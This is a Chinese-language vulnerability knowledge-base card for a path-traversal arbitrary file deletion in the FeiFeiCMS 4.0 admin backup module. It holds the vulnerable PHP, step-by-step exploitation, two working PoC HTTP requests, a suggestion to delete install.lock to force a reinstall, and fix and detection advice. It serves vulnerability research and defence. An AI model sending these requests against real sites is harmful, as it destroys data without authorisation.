---
id: web-php-feifeicms-admin-data-del-bak-unlink-traversal
title: FeiFeiCMS 4.0 后台 DataAction del()/delall() 任意文件删除：$_GET[id] / $_POST[ids] 直接拼到 DATA_PATH._bak/ 后 @unlink 未过滤 ../，先用 Admin-Data-Insert 备份建出 _bak 目录即可删任意文件
type: scenario
domain: web
path: web/php
technique: feifeicms-data-action-unlink-bak-traversal
tags:
- php
- cms
- feifeicms
- file-delete
- unlink
- path-traversal
- backend
- code-audit
affected_versions: FeiFeiCMS 4.0
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1380
  verified_at: '2026-12-18T21:53:36+08:00'
  notes: 已对照原文及图01-06核对：DataAction del/delall 源码（trim($_GET['id'])/$_POST['ids'] 直接拼 DATA_PATH.'_bak/' 后 @unlink）、_bak 默认不存在、insert() 备份经 write_file/mkdirss 建目录、filesize<512 报错与 strlen($sql)>=$filesize*1000 分卷条件、POST Admin-Data-Insert（ids[]、filesize=512、__hash__=75c3...）及 GET admin-data-del 穿越删除响应，均与原文/截图一致；affected_versions=FeiFeiCMS 4.0 取自原文标题，保留；无 CVE。
url: /docs/web/php/web-php-feifeicms-admin-data-del-bak-unlink-traversal/
draft: false
kb_aliases:
- FeiFeiCMS 任意文件删除
- FeiFeiCMS DataAction del
- FeiFeiCMS _bak 目录穿越
- Admin-Data-Insert 备份建目录
- feifeicms 文件删除
---

## 一句话结论

FeiFeiCMS 4.0 后台 `Lib/Lib/Action/Admin/DataAction.class.php` 的 `del()` / `delall()` 把 `$_GET['id']` / `$_POST['ids']` 直接拼到 `DATA_PATH.'_bak/'` 后 `@unlink`，未过滤 `../`——先调用数据库备份功能（`Admin-Data-Insert`）让 `_bak` 目录被创建出来（默认不存在），再用 `id=../../../../../.../目标文件` 就能删除任意 Web 进程可删的文件（`delall` 同理可批量删）。

## 原理

- 漏洞代码（DataAction.class.php 两处）：
  ```php
  public function del(){
      $filename = trim($_GET['id']);
      @unlink(DATA_PATH.'_bak/'.$filename);
      $this->success($filename.'已经删除！');
  }
  //删除所有分卷文件
  public function delall(){
      foreach($_POST['ids'] as $value){
          @unlink(DATA_PATH.'_bak/'.$value);
      }
      $this->success('批量删除分卷文件成功！');
  }
  ```
  `id` / `ids` 都是用户输入，直接拼接后进 `unlink`，`../` 由文件系统解析后逃出 `_bak` 目录。
- **前置条件（原文的关键点）**：`DATA_PATH.'_bak/'` 目录默认不存在，不存在的路径 `unlink` 无效。全局搜 `_bak` 找到同文件 `insert()`（数据库分卷备份）：`$file = DATA_PATH.'_bak/'; $filename = $file.date('Ymd').'_'.$random.'_'.$p.'.sql'; write_file($filename,$sql);`，`write_file` 里 `if (!is_dir($dir)) mkdirss($dir);` 递归建目录。所以先成功做一次备份就能把 `_bak` 建出来。
- 备份触发条件：`POST ?s=Admin-Data-Insert`，`ids[]` 传表名数组（如 ff_admin、ff_ads…ff_vod）、`filesize` 必须 ≥512（原文提示要满足 `strlen($sql) >= $filesize*1000` 才会触发分卷写文件）。
- 备份成功后 `Runtime/Data/_bak/` 下出现 `20181207_<md5>_1.sql` 等文件（原文截图）。
- 之后 `GET ?s=/admin-data-del&id=<相对穿越路径>` 删除；`delall` 把 `ids[]` 换成穿越路径数组即可批量删除。

## 触发条件

- FeiFeiCMS 4.0 后台管理员会话（管理后台 Data 模块，ThinkPHP 2.1 风格 `index.php?s=/admin-data-del` 路由）。
- 能先执行一次数据库备份使 `_bak` 目录存在（后台“数据库备份”功能正常可用，需带表单 `__hash__`）。
- Web 进程对目标文件有删除权限。

## 利用步骤

1. 登录后台，进入数据库备份，抓包 `POST /4.0.181010/index.php?s=Admin-Data-Insert`，记录 `ids[]`、`filesize=512`、`submit`、`__hash__`。
2. 发送备份（如 `ids[]=ff_admin&ids[]=ff_ads&...&filesize=512&...`）→ 备份成功，`Runtime/Data/_bak/20181207_xxxx_1.sql` 生成，`_bak` 目录被建好。
3. 构造删除请求：`GET /4.0.181010/index.php?s=/admin-data-del&id=../../../../../../../../../Users/wq/Desktop/123.txt`。
4. 响应“.../Users/wq/Desktop/123.txt已经删除！”，终端 `ls` 确认文件消失。
5. 批量用 `delall`：POST `ids[]=../../...`（原文称“另一处原理相同，这里不再测试”）。

## PoC

```http
POST /4.0.181010/index.php?s=Admin-Data-Insert HTTP/1.1
Host: localhost:8888
Content-Type: application/x-www-form-urlencoded

ids%5B%5D=ff_admin&ids%5B%5D=ff_ads&...&ids%5B%5D=ff_vod&filesize=512&submit=...&__hash__=75c3b8b80b589033be55bcea4eac3e69
```

```http
GET /4.0.181010/index.php?s=/admin-data-del&id=../../../../../../../../../Users/wq/Desktop/123.txt HTTP/1.1
Host: localhost:8888
Cookie: PHPSESSID=<admin>
```

响应含 `.../Users/wq/Desktop/123.txt已经删除！`。

## 变体与关联

- 同 CMS 另一处任意文件删除（TplAction::del 直接用绝对路径 unlink）：`web-php-feifeicms-admin-tpl-del-unlink-absolute-path`。
- 同类“后台数据库备份目录 + 穿越 unlink”卡：`web-php-oa-dbbackup-del-choice-traversal`、`web-php-qibo-cms-admin-mysql-del-baktime-del-file-arbitrary-delete`、`web-php-ibos-database-restore-key-unlink-traversal`、`web-php-xdcms-data-delete-path-traversal-unlink-dir`。
- 变体：删 `install.lock`/配置文件后可触发重装或业务异常（常见放大，原文未演示）；`delall` 为 POST 批量版本（原文未实测）。

## 检测与防御

- 修复：对 `id`/`ids` 做 basename 或 `realpath` 前缀校验（结果必须仍在 `_bak` 目录内），删除前检查 `..`、绝对路径。
- 检测：请求 `id`/`ids` 含 `../` 或绝对路径；数据备份目录之外的 unlink 行为；`_bak` 目录出现异常备份文件。
- 加固：后台接口加 CSRF token；最小化后台文件删除权限。
